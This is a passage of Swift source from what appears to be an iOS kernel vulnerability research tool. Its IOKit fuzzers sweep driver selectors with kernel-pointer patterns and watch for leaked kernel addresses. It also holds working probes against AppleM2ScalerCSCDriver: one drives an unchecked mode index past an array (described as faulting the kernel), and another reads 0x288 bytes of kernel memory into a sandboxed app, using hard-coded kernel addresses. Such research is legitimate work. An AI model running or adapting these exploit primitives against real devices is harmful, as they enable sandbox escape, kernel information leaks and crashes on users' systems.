        func callOnce() -> UInt32 {
            if useAsync, let af = asyncCall {
                var wake: UInt32 = 0
                _ = mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &wake)
                var refs: [UInt64] = [1, 2, 3, 4, 5, 6, 7, 8]
                let kr: Int32 = refs.withUnsafeMutableBufferPointer { rp -> Int32 in
                    sIn.withUnsafeBytes { src -> Int32 in
                        sOut.withUnsafeMutableBytes { dst -> Int32 in
                            af(conn, sel, wake, rp.baseAddress, 8, input, UInt32(sic),
                               src.baseAddress!, st, &out, &soCnt, dst.baseAddress!, &sosCnt)
                        }
                    }
                }
                _ = mach_port_deallocate(mach_task_self_, wake)
                return UInt32(bitPattern: kr)
            }
            let kr: Int32 = sIn.withUnsafeBytes { src -> Int32 in
                sOut.withUnsafeMutableBytes { dst -> Int32 in
                    sync(conn, sel, input, UInt32(sic), src.baseAddress!, st,
                         &out, &soCnt, dst.baseAddress!, &sosCnt)
                }
            }
            return UInt32(bitPattern: kr)
        }

        func fillRandom() {
            for i in 0..<input.count { input[i] = rnd() }
            if let s0 = fixedScalar0, !input.isEmpty { input[0] = s0 }
            for i in 0..<sIn.count { sIn[i] = UInt8(truncatingIfNeeded: rnd() >> 7) }
            for (off, val, wdt) in fixed {
                var v = val
                for b in 0..<max(wdt, 1) {
                    let o = off + b
                    if o >= 0 && o < sIn.count { sIn[o] = UInt8(v & 0xff) }
                    v >>= 8
                }
            }
        }

        for i in 0..<input.count { input[i] = 0 }
        for i in 0..<sIn.count { sIn[i] = 0 }
        let base = callOnce()

        var drift = 0
        var lines = [String(format: "cfuzz: %@ sel %u %@ si=%d st=%#x so=%d sto=%#x iters=%d seed=%#llx%@",
                            service, sel, useAsync ? "async" : "sync", sic, st, soc, sos, iters, seed,
                            fixedScalar0.map { String(format: " s0=%#llx", $0) } ?? ""),
                     String(format: "  baseline(zeroed) -> 0x%08x  journal %@", base, journal)]
        for it in 0..<iters {
            fillRandom()
            note("PRE svc=\(service) sel=\(sel) it=\(it)")
            let code = callOnce()
            if code != base {
                drift += 1
                note(String(format: "DRIFT it=%d code=0x%08x", it, code))
                if drift <= 8 { lines.append(String(format: "  drift it %d -> 0x%08x", it, code)) }
            }
        }
        note(String(format: "DONE iters=%d drift=%d base=0x%08x", iters, drift, base))
        lines.append(String(format: "  drift %d/%d vs 0x%08x%@", drift, iters, base,
                            drift == 0 ? " — content-independent" : " — CONTENT SENSITIVE"))
        return lines.joined(separator: "\n") + "\n"
    }

    private func cmdSelSweep(args: [String]) -> String {
        var only: String? = nil
        var svcList: [String]? = nil
        var skip = Set<String>()
        var onlySel: Int? = nil
        var onlyType: UInt32? = nil
        var npat = 4
        var budget = 30.0
        for a in args {
            if a.hasPrefix("svc=") {
                let v = String(a.dropFirst(4))
                if v.contains(",") { svcList = v.split(separator: ",").map(String.init) }
                else { only = v }
            }
            else if a.hasPrefix("skip=") { skip = Set(String(a.dropFirst(5)).split(separator: ",").map(String.init)) }
            else if a.hasPrefix("sel=") { onlySel = Int(a.dropFirst(4)) }
            else if a.hasPrefix("type=") { onlyType = UInt32(a.dropFirst(5)) }
            else if a.hasPrefix("pats=") { npat = max(1, min(4, Int(a.dropFirst(5)) ?? 4)) }
            else if a.hasPrefix("secs=") { budget = Double(a.dropFirst(5)) ?? 30 }
        }
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit",
                               RTLD_LAZY) else { return "selsweep: dlopen IOKit failed\n" }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fGetClass = dlsym(kit, "IOObjectGetClass"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "selsweep: dlsym missing\n"
        }
        let ioGetClass = unsafeBitCast(fGetClass, to:
            (@convention(c) (UInt32, UnsafeMutablePointer<CChar>?) -> Int32).self)
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        let journal = docDir + "/selsweep_journal.log"
        let digestPath = docDir + "/selsweep.txt"
        if !FileManager.default.fileExists(atPath: journal) {
            FileManager.default.createFile(atPath: journal, contents: nil)
        }
        let jh = FileHandle(forWritingAtPath: journal)
        jh?.seekToEndOfFile()
        func note(_ line: String) {
            jh?.write(Data("\(Date()): \(line)\n".utf8))
            // Fsync so a kernel panic mid-sweep cannot lose the last PRE line.
            jh?.synchronizeFile()
        }

        // Structure-size ladder for kIOUCVariableStructureSize. Small sizes
        // first, then the sizes where off-by-one/rounding bugs live, then a
        // couple of large ones. Kept short because a shape with both st and sos
        // variable multiplies out.
        let ladder = [0, 1, 4, 8, 16, 24, 0x58, 0x100, 0x1ff, 0x400]
        let KERNEL_PTR: UInt64 = 0xfffffff007004000

        func shapesFor(_ name: String) -> [SvcSweepTable.Shape] {
            if let e = SvcSweepTable.services.first(where: { $0.name == name }) {
                return e.shapes
            }
            if SvcSweepTable.genericServices.contains(name) {
                return SvcSweepTable.genericShapes
            }
            return []
        }

        // Deterministic service order: exact-shape services first (the point of
        // this campaign), then the generic-surface set.
        var svcNames = SvcSweepTable.services.map { $0.name }
        svcNames += SvcSweepTable.genericServices
        if let l = svcList { svcNames = l }
        else if let o = only { svcNames = [o] }
        if !skip.isEmpty { svcNames = svcNames.filter { !skip.contains($0) } }

        let deadline = Date().addingTimeInterval(budget)
        var lines = ["selsweep: \(svcNames.count) service(s), \(npat) pattern(s), "
                     + "budget \(Int(budget))s", "journal: \(journal)"]
        var totalCalls = 0

        for name in svcNames {
            guard let dict = ioMatch(name) else { lines.append("  \(name): no dict"); continue }
            let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
            if svc == 0 { lines.append("  \(name): not present"); continue }
            var conn: UInt32 = 0
            var usedType: UInt32 = 0
            var opened = false
            // Open-type range: honour an explicit `type=`, else sweep 0..7.
            // This used to be fixed at 0...3, so a client that only opens at
            // type 4..7 (svcscan shows AppleCLCD2/AppleJPEGDriver/AppleKeyStore/
            // AppleM2ScalerCSCDriver reachable at types 0..7, and
            // H1xANELoadBalancer at 1 and 4) was reported "cannot open (t0..t3)".
            let typeRange: [UInt32] = onlyType.map { [$0] } ?? Array(0...7)
            for t: UInt32 in typeRange {
                conn = 0
                if ioOpen(svc, task, t, &conn) == 0 && conn != 0 { usedType = t; opened = true; break }
            }
            if !opened {
                lines.append("  \(name): cannot open (t\(typeRange.first!)..t\(typeRange.last!))")
                continue
            }
            var cname = [CChar](repeating: 0, count: 128)
            let ckr = cname.withUnsafeMutableBufferPointer { ioGetClass(conn, $0.baseAddress) }
            let connClass = ckr == 0 ? String(cString: cname) : "?\(ckr)"

            let shapes = shapesFor(name)
            // hits keyed by (skey) where skey = si,st,so,sos; value = codes by pattern
            var reached: [String: [UInt32?]] = [:]
            var selOrder: [Int] = []
            var seenSel = Set<Int>()
            var calls = 0
            var guardHits = 0

            for sh in shapes {
                if let s = onlySel, sh.sel != s { continue }
                if Date() > deadline { break }
                if !seenSel.contains(sh.sel) { seenSel.insert(sh.sel); selOrder.append(sh.sel) }
                let stSizes = sh.st < 0 ? ladder : [sh.st]
                let sosSizes = sh.sos < 0 ? ladder : [sh.sos]
                // cap the cross product: if both are variable, pair the ladders
                var pairs: [(Int, Int)] = []
                if sh.st < 0 && sh.sos < 0 {
                    for i in ladder.indices { pairs.append((ladder[i], ladder[i])) }
                    pairs.append((0, ladder[ladder.count - 1]))
                    pairs.append((ladder[ladder.count - 1], 0))
                } else {
                    for a in stSizes { for b in sosSizes { pairs.append((a, b)) } }
                }
                for (stSize, sosSize) in pairs {
                    for pat in 0..<npat {
                        if Date() > deadline { break }
                        note("PRE svc=\(name) sel=\(sh.sel) si=\(sh.si) st=\(stSize) "
                             + "so=\(sh.so) sos=\(sosSize) pat=\(pat)")
                        var input = [UInt64](repeating: 0, count: max(sh.si, 1))
                        for i in 0..<sh.si {
                            switch pat {
                            case 1: input[i] = UInt64(i + 1)
                            case 2: input[i] = 0xffffffffffffffff
                            case 3: input[i] = KERNEL_PTR
                            default: input[i] = 0
                            }
                        }
                        var sIn = [UInt8](repeating: 0, count: max(stSize, 1))
                        let gcount = 64
                        var sOut = [UInt8](repeating: 0xAA, count: max(sosSize, 1) + gcount)
                        for i in 0..<max(stSize, 1) {
                            switch pat {
                            case 1: sIn[i] = UInt8(truncatingIfNeeded: i)
                            case 2: sIn[i] = 0xff
                            default: sIn[i] = 0
                            }
                        }
                        if pat == 3 {   // repeating little-endian kernel-text pointer
                            var i = 0
                            while i + 8 <= stSize {
                                for j in 0..<8 {
                                    sIn[i + j] = UInt8(truncatingIfNeeded: KERNEL_PTR >> UInt64(8 * j))
                                }
                                i += 8
                            }
                        }
                        var out = [UInt64](repeating: 0, count: max(sh.so, 1))
                        var soCnt: UInt32 = UInt32(sh.so)
                        var stoCnt = sosSize
                        let kr = sIn.withUnsafeBytes { src -> Int32 in
                            sOut.withUnsafeMutableBytes { dst -> Int32 in
                                call(conn, UInt32(sh.sel), input, UInt32(sh.si),
                                     src.baseAddress!, stSize, &out, &soCnt,
                                     dst.baseAddress!, &stoCnt)
                            }
                        }
                        calls += 1; totalCalls += 1
                        // guard: any byte past the declared output size changed?
                        if sosSize >= 0 {
                            var over = false
                            sOut.withUnsafeMutableBytes { dst -> Void in
                                let p = dst.baseAddress!.assumingMemoryBound(to: UInt8.self)
                                for i in sosSize..<(sosSize + gcount) where p[i] != 0xAA { over = true; break }
                            }
                            if over { guardHits += 1 }
                        }
                        let code = UInt32(bitPattern: kr)
                        if code != 0xe00002c2 {
                            let skey = "\(sh.sel)/\(sh.si)/\(sh.st)/\(sh.so)/\(sh.sos)/\(stSize)/\(sosSize)"
                            if reached[skey] == nil { reached[skey] = [UInt32?](repeating: nil, count: npat) }
                            reached[skey]![pat] = code
                        }
                        // scan struct-out and scalar-out for kernel-range values
                        let KRANGE_SS: UInt64 = 0xfffffff000000000
                        let KTEXT_SS:  UInt64 = 0xfffffff040000000
                        func clsSS(_ v: UInt64) -> String? {
                            guard v >= KRANGE_SS else { return nil }
                            return v < KTEXT_SS ? "kernel-text?" : "kernel-data/other?"
                        }
                        // scalar outputs
                        for (oi, ov) in out.prefix(Int(soCnt)).enumerated() {
                            if let c = clsSS(ov) {
                                note("KPTR sel=\(sh.sel) so[\(oi)]=\(String(format:"%#018llx",ov)) [\(c)] kr=\(String(format:"%#x",code))")
                                lines.append(String(format:"    KPTR sel=%d so[%d]=%#018llx [%@] kr=%#x pat=%d",
                                                    sh.sel, oi, ov, c, code, pat))
                            }
                        }
                        // struct output
                        sOut.withUnsafeBytes { p in
                            let ptr = p.baseAddress!.assumingMemoryBound(to: UInt64.self)
                            for i in 0..<(stoCnt/8) {
                                let v = ptr[i]
                                if let c = clsSS(v) {
                                    note("KPTR sel=\(sh.sel) sOut[+\(i*8)]=\(String(format:"%#018llx",v)) [\(c)] kr=\(String(format:"%#x",code))")
                                    lines.append(String(format:"    KPTR sel=%d sOut[+%d]=%#018llx [%@] kr=%#x pat=%d",
                                                        sh.sel, i*8, v, c, code, pat))
                                }
                            }
                        }
                    }
                }
            }
            _ = ioClose(conn)
            let nReached = reached.count
            lines.append("  \(name): type \(usedType) client=\(connClass), "
                         + "\(shapes.count) shapes, \(calls) calls, \(nReached) reached"
                         + (guardHits > 0 ? ", GUARD=\(guardHits)" : ""))
            for sel in selOrder {
                var sbuf: [String] = []
                for sh in shapes where sh.sel == sel {
                    let stSizes = sh.st < 0 ? ladder : [sh.st]
                    let sosSizes = sh.sos < 0 ? ladder : [sh.sos]
                    var pairs: [(Int, Int)] = []
                    if sh.st < 0 && sh.sos < 0 {
                        for i in ladder.indices { pairs.append((ladder[i], ladder[i])) }
                        pairs.append((0, ladder[ladder.count - 1]))
                        pairs.append((ladder[ladder.count - 1], 0))
                    } else { for a in stSizes { for b in sosSizes { pairs.append((a, b)) } } }
                    for (stSize, sosSize) in pairs {
                        let skey = "\(sh.sel)/\(sh.si)/\(sh.st)/\(sh.so)/\(sh.sos)/\(stSize)/\(sosSize)"
                        guard let codes = reached[skey] else { continue }
                        var distinct = Set<UInt32>()
                        var n = 0
                        for c in codes { if let c = c { distinct.insert(c); n += 1 } }
                        let star = distinct.count > 1 ? "*" : " "
                        let cd = distinct.sorted().map { String(format: "0x%08x", $0) }
                            .joined(separator: ",")
                        let stTag = sh.st < 0 ? "st=VAR[\(stSize)]" : "st=\(sh.st)"
                        let sosTag = sh.sos < 0 ? "sos=VAR[\(sosSize)]" : "sos=\(sh.sos)"
                        sbuf.append(String(format: "     %@ si=%-2d %@ so=%-2d %@ -> %@ (%dp)",
                                           star, sh.si, stTag, sh.so, sosTag, cd, n))
                    }
                }
                if !sbuf.isEmpty {
                    lines.append(String(format: "     sel %-3d", sel))
                    lines.append(contentsOf: sbuf)
                }
            }
        }
        lines.append("  total calls: \(totalCalls)")
        let digest = lines.joined(separator: "\n") + "\n"
        try? digest.write(toFile: digestPath, atomically: true, encoding: .utf8)
        note("DONE calls=\(totalCalls)")
        return digest + "digest: \(digestPath)\n"
    }

    /// AppleCLCD2 opens IOMobileFramebufferUserClient — same dispatch as IMF [O STATUS §126].
    private func cmdCLCDFuzz(args: [String]) -> String {
        _ = args
        return cmdIMFFuzz(args: ["AppleCLCD2"])
    }

    /// IOSurfaceAcceleratorClient legacy IOExternalMethod 0x30 table @ 0x7e42e70 [O STATUS §125].
    private func cmdScalerFuzz(args: [String]) -> String {
        _ = args
        let probes: [(Int, Int, Int, Int, Int)] = [
            (0, 0, 0, 0, 0), (1, 0, 0x1b0, 0, 0), (2, 0, 0, 0, 0), (3, 0, 0, 0, 0),
            (4, 0, 0x20, 0, 0), (5, 0, 0, 1, 0), (6, 0, 0xfa8, 0, 0),
            (7, 0, 8, 0, 0), (8, 0, 8, 0, 0), (9, 0, 0x10, 0, 0),
            (10, 0, 0x18, 0, 0), (11, 0, 0, 0, 0x298),
        ]
        return ioExactMethodProbe(service: "AppleM2ScalerCSCDriver", label: "scalerfuzz",
                                  probes: probes)
    }

    /// scalermode — submit a real surface copy with a chosen selector-10 mode.
    ///
    /// Selector 10 stores the caller's u32 into client+0x158 without a range
    /// check. Selector 1 copies that value to op+0xc94, where the ring builder
    /// uses it as an index into the scaler array at [client+0x40 + mode*8].
    /// Modes 0-3 are the intended range; mode >= 4 reads past the array.
    /// This probe creates a 64x64 BGRA source/destination pair, submits an
    /// async copy, and polls the destination surface so op completion is
    /// observable even though the submit call only reports acceptance.
    private func cmdScalerMode(args: [String]) -> String {
        let modeArg = (args.first ?? "0").lowercased()
        let mode: UInt32 = modeArg.hasPrefix("0x")
            ? (UInt32(modeArg.dropFirst(2), radix: 16) ?? 0)
            : (UInt32(modeArg) ?? 0)
        let asyncSubmit = !args.contains("sync")
        let skipSubmit = args.contains("nosubmit")
        let pollMs = args.dropFirst().compactMap { Int($0) }.first ?? 400
        // Optional key=value overrides so the probe can drive planar formats and
        // real scaling, which are the configurations that engage the scaler
        // pipeline instead of a same-size packed blit.
        var fmt: UInt32 = 0x42475241   // 'BGRA'
        var srcW = 64, srcH = 64, dstW = 64, dstH = 64
        for a in args {
            let kv = a.split(separator: "=", maxSplits: 1).map(String.init)
            guard kv.count == 2 else { continue }
            let v = kv[1].lowercased()
            switch kv[0].lowercased() {
            case "fmt":
                if v.count == 4 {
                    fmt = v.utf8.reduce(0) { ($0 << 8) | UInt32($1) }
                } else if v.hasPrefix("0x"), let n = UInt32(v.dropFirst(2), radix: 16) {
                    fmt = n
                }
            case "sw": srcW = Int(v) ?? srcW
            case "sh": srcH = Int(v) ?? srcH
            case "dw": dstW = Int(v) ?? dstW
            case "dh": dstH = Int(v) ?? dstH
            default: break
            }
        }
        let srcBytes = max(0x4000, srcW * srcH * 4)
        let dstBytes = max(0x4000, dstW * dstH * 4)
        var lines = ["scalermode — sel10 mode=\(mode) fmt=0x\(String(fmt, radix: 16)) \(srcW)x\(srcH)->\(dstW)x\(dstH) submit=\(skipSubmit ? "none" : (asyncSubmit ? "async" : "sync"))"]
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return lines.joined(separator: "\n") + "\n  dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return lines.joined(separator: "\n") + "\n  dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        // Planar 4:2:0 formats carry one byte per element; packed formats four.
        let planar = fmt == 0x34323066 || fmt == 0x34323076
            || fmt == 0x4e563132 || fmt == 0x34323069
        let bpe = planar ? 1 : 4

        func makeSurface(_ w: Int, _ h: Int) -> IOSurfaceRef? {
            let p: [AnyHashable: Any] = [
                kIOSurfaceWidth: w, kIOSurfaceHeight: h,
                kIOSurfaceBytesPerElement: bpe, kIOSurfacePixelFormat: fmt,
            ]
            return IOSurfaceCreate(p as CFDictionary)
        }
        guard let src = makeSurface(srcW, srcH),
              let dst = makeSurface(dstW, dstH) else {
            return lines.joined(separator: "\n") + "\n  IOSurfaceCreate failed\n"
        }
        let srcID = IOSurfaceGetID(src)
        let dstID = IOSurfaceGetID(dst)
        lines.append(String(format: "  surfaces src=%u dst=%u alloc=%d/%d",
                            srcID, dstID,
                            IOSurfaceGetAllocSize(src), IOSurfaceGetAllocSize(dst)))

        func fill(_ surface: IOSurfaceRef, _ value: UInt8) {
            var s: UInt32 = 0
            _ = IOSurfaceLock(surface, [], &s)
            let base = IOSurfaceGetBaseAddress(surface)
            memset(base, Int32(value), IOSurfaceGetAllocSize(surface))
            _ = IOSurfaceUnlock(surface, [], &s)
        }
        func counts(_ surface: IOSurfaceRef) -> (Int, Int) {
            var s: UInt32 = 0
            _ = IOSurfaceLock(surface, [], &s)
            var a = 0
            var b = 0
            let n = min(IOSurfaceGetAllocSize(surface), dstBytes)
            let p = IOSurfaceGetBaseAddress(surface).assumingMemoryBound(to: UInt8.self)
            for i in 0..<n {
                if p[i] == 0x41 { a += 1 }
                if p[i] == 0xcc { b += 1 }
            }
            _ = IOSurfaceUnlock(surface, [], &s)
            return (a, b)
        }
        fill(src, 0x41)
        fill(dst, 0xcc)
        let pre = counts(dst)
        lines.append("  pre-submit dst src-bytes=\(pre.0) canary=\(pre.1)")

        guard let dict = ioMatch("AppleM2ScalerCSCDriver") else {
            return lines.joined(separator: "\n") + "\n  IOServiceMatching failed\n"
        }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return lines.joined(separator: "\n") + "\n  service not present\n" }
        var conn: UInt32 = 0
        var opened = false
        for t: UInt32 in 0...3 {
            conn = 0
            if ioOpen(svc, task, t, &conn) == 0 && conn != 0 { opened = true; break }
        }
        if !opened { return lines.joined(separator: "\n") + "\n  cannot open\n" }

        // The completion ring builder is the only consumer of the mode-indexed
        // array. Attach a notification port so the async completion path has a
        // client to signal; if that path runs, a wild mode faults immediately.
        var notifyPort: mach_port_t = 0
        if args.contains("notify"), let fSetNP = dlsym(kit, "IOConnectSetNotificationPort") {
            let setNP = unsafeBitCast(fSetNP, to:
                (@convention(c) (UInt32, UInt32, UInt32, UInt) -> Int32).self)
            if mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &notifyPort) == KERN_SUCCESS {
                let nkr = setNP(conn, 0, notifyPort, 0)
                lines.append(String(format: "  notify port=%u set=0x%08x", notifyPort, UInt32(bitPattern: nkr)))
            }
        }

        var modeBuf = [UInt8](repeating: 0, count: 0x18)
        withUnsafeBytes(of: mode) { modeBuf.replaceSubrange(0..<4, with: $0) }
        var outCnt: UInt32 = 0
        var stOutCnt = 0
        let modeKR = modeBuf.withUnsafeBytes { mb -> Int32 in
            call(conn, 10, nil, 0, mb.baseAddress, 0x18, nil, &outCnt, nil, &stOutCnt)
        }
        lines.append(String(format: "  sel10 kr=0x%08x", UInt32(bitPattern: modeKR)))
        if modeKR != 0 { _ = ioClose(conn); return lines.joined(separator: "\n") + "\n" }

        if !skipSubmit {
            var sub = [UInt8](repeating: 0, count: 0x1b0)
            withUnsafeBytes(of: srcID) { sub.replaceSubrange(0..<4, with: $0) }
            withUnsafeBytes(of: dstID) { sub.replaceSubrange(4..<8, with: $0) }
            var flag: UInt64 = asyncSubmit ? 1 : 0
            withUnsafeBytes(of: &flag) { sub.replaceSubrange(8..<16, with: $0) }
            var sOut = [UInt64](repeating: 0, count: 1)
            var sOutCnt: UInt32 = 0
            stOutCnt = 0
            let kr = sub.withUnsafeBytes { sb -> Int32 in
                call(conn, 1, nil, 0, sb.baseAddress, sub.count,
                     &sOut, &sOutCnt, nil, &stOutCnt)
            }
            lines.append(String(format: "  sel1 kr=0x%08x", UInt32(bitPattern: kr)))
        }

        let deadline = Date().addingTimeInterval(Double(pollMs) / 1000.0)
        var last = (-1, -1)
        while Date() < deadline {
            let c = counts(dst)
            if c != last { lines.append("  poll src-bytes=\(c.0) canary=\(c.1)"); last = c }
            if c.0 > 0 { break }
            usleep(10000)
        }
        let final = counts(dst)
        lines.append("  final src-bytes=\(final.0) canary=\(final.1)/\(min(IOSurfaceGetAllocSize(dst), dstBytes))")
        usleep(200000)
        _ = ioClose(conn)
        return lines.joined(separator: "\n") + "\n"
    }

    /// scalerleak — AppleM2ScalerCSCDriver selector 11.
    ///
    /// The legacy 0x30-stride table at 0xfffffff007f0dea0 declares selector 11
    /// as structOut=0x288 with no struct input. The handler at
    /// 0xfffffff008db0560 checks that *outputStructCnt == 0x288 and then copies
    /// 0x288 bytes from the provider's first-set slot descriptor
    /// ([provider->slot[i] + 0xb0]) straight into the caller's output buffer.
    /// That source is kernel memory, so a successful call returns a kernel
    /// object image to the sandboxed app.
    private func cmdScalerLeak(args: [String]) -> String {
        let live = args.contains("live")
        let asyncSubmit = args.contains("async")
        var lines = ["scalerleak — AppleM2ScalerCSCDriver sel 11 structOut=0x288 (kernel object read)"
                     + (live ? " [live submit\(asyncSubmit ? " async" : " sync")]" : "")]
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return lines.joined(separator: "\n") + "\n  dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return lines.joined(separator: "\n") + "\n  dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        guard let dict = ioMatch("AppleM2ScalerCSCDriver") else {
            return lines.joined(separator: "\n") + "\n  IOServiceMatching failed\n"
        }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return lines.joined(separator: "\n") + "\n  service not present\n" }
        var conn: UInt32 = 0
        var opened = false
        var usedType: UInt32 = 0
        for t: UInt32 in 0...3 {
            conn = 0
            if ioOpen(svc, task, t, &conn) == 0 && conn != 0 {
                usedType = t; opened = true; break
            }
        }
        if !opened { return lines.joined(separator: "\n") + "\n  cannot open\n" }
        defer { _ = ioClose(conn) }
        lines.append("  open type \(usedType)")

        func dump(_ tag: String, _ buf: [UInt8], _ kr: Int32) {
            lines.append(String(format: "  %@ kr=0x%08x bytes=%d",
                                tag, UInt32(bitPattern: kr), buf.count))
            var i = 0
            while i < buf.count {
                let n = min(16, buf.count - i)
                let hex = (0..<n).map { String(format: "%02x", buf[i + $0]) }
                    .joined(separator: " ")
                lines.append(String(format: "    %04x  %@", i, hex))
                i += 16
            }
            var q = 0
            while q + 8 <= buf.count {
                var v: UInt64 = 0
                for b in 0..<8 { v |= UInt64(buf[q + b]) << (8 * UInt64(b)) }
                if v != 0 {
                    let note = (v >> 48) == 0xffff ? "  <- kernel VA" : ""
                    lines.append(String(format: "    +%03x  %016llx%@", q, v, note))
                }
                q += 8
            }
        }

        // Does the selector-10 mode index the selector-11 leak source? If the
        // 0x288-byte image changes with the mode, the fixed disclosure becomes
        // a mode-indexed kernel read.
        if args.contains("sweep") {
            for m: UInt32 in [0, 1, 2, 3, 4, 5, 6, 7, 0x100] {
                var mb = [UInt8](repeating: 0, count: 0x18)
                withUnsafeBytes(of: m) { mb.replaceSubrange(0..<4, with: $0) }
                var oc: UInt32 = 0
                var sc = 0
                let mkr = mb.withUnsafeBytes { p -> Int32 in
                    call(conn, 10, nil, 0, p.baseAddress, 0x18, nil, &oc, nil, &sc)
                }
                var buf = [UInt8](repeating: 0, count: 0x288)
                var sz = 0x288
                var o2: UInt32 = 0
                var s2 = 0
                var zero: UInt64 = 0
                let kr = withUnsafePointer(to: &zero) { sp in
                    buf.withUnsafeMutableBytes { d -> Int32 in
                        call(conn, 11, sp, 0, nil, 0, nil, &o2, d.baseAddress!, &sz)
                    }
                }
                var sum: UInt64 = 0
                for b in buf { sum = sum &* 31 &+ UInt64(b) }
                let head = buf.prefix(16).map { String(format: "%02x", $0) }.joined()
                lines.append(String(format: "  mode %-4u sel10=0x%08x sel11=0x%08x sum=%016llx head=%@",
                                    m, UInt32(bitPattern: mkr), UInt32(bitPattern: kr), sum, head))
            }
            return lines.joined(separator: "\n") + "\n"
        }

        // Control: the old 0x298 probe size must be rejected before the handler.
        do {
            var buf = [UInt8](repeating: 0, count: 0x298)
            var sz = 0x298
            var outCnt: UInt32 = 0
            var scalar: UInt64 = 0
            let kr = withUnsafePointer(to: &scalar) { sp in
                buf.withUnsafeMutableBytes { dst -> Int32 in
                    call(conn, 11, sp, 0, nil, 0, nil, &outCnt, dst.baseAddress!, &sz)
                }
            }
            lines.append(String(format: "  ctrl 0x298 -> 0x%08x (expect 0xe00002c2)",
                                UInt32(bitPattern: kr)))
        }

        func leak(_ tag: String) {
            var buf = [UInt8](repeating: 0, count: 0x288)
            var sz = 0x288
            var outCnt: UInt32 = 0
            var scalar: UInt64 = 0
            let kr = withUnsafePointer(to: &scalar) { sp in
                buf.withUnsafeMutableBytes { dst -> Int32 in
                    call(conn, 11, sp, 0, nil, 0, nil, &outCnt, dst.baseAddress!, &sz)
                }
            }
            dump(tag, buf, kr)
        }

        leak("sel11 pass1")
        if live {
            // Bind a real 32x32 BGRA surface pair to the provider through the
            // ordinary selector-1 sync path, then re-read the slot context.
            let props: [AnyHashable: Any] = [
                kIOSurfaceWidth: 32, kIOSurfaceHeight: 32,
                kIOSurfaceBytesPerElement: 4, kIOSurfacePixelFormat: 0x42475241,
            ]
            if let src = IOSurfaceCreate(props as CFDictionary),
               let dst = IOSurfaceCreate(props as CFDictionary) {
                let srcID = IOSurfaceGetID(src)
                let dstID = IOSurfaceGetID(dst)
                lines.append(String(format: "  live surfaces src=%u dst=%u", srcID, dstID))
